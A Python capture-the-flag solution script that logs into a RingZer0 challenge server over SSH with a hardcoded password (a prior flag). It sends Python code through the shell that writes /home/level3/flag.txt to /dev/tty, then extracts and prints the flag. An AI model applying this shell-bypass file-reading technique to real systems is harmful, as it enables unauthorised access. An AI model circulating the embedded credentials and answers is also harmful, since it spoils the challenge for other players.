#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10220
USER = "level3"
PASSWORD = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="xterm", width=180, height=60)
    transcript = [f"NONCE={nonce}\n", read_some(chan, 2.0)]
    chan.send("python3\n")
    transcript.append("\n$ python3\n")
    transcript.append(read_some(chan, 1.5))
    code = (
        "import sys,os\n"
        "t=open('/dev/tty','w')\n"
        f"t.write('NONCE_ECHO={nonce}\\n')\n"
        "t.write(open('/home/level3/flag.txt').read()+'\\n')\n"
        "t.flush()\n"
    )
    chan.send(code)
    transcript.append("\n$ <python tty read code>\n")
    transcript.append(read_some(chan, 2.0))
    chan.send("raise SystemExit\n")
    transcript.append(read_some(chan, 0.8))
    chan.close()
    client.close()

    text = "".join(transcript)
    sys.stdout.write(text)
    flags = FLAG_RE.findall(text)
    if not flags:
        print("NO_FLAG")
        return 1
    print(f"LEVEL3_FLAG={flags[-1]}")
    print(f"NONCE_FINAL={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
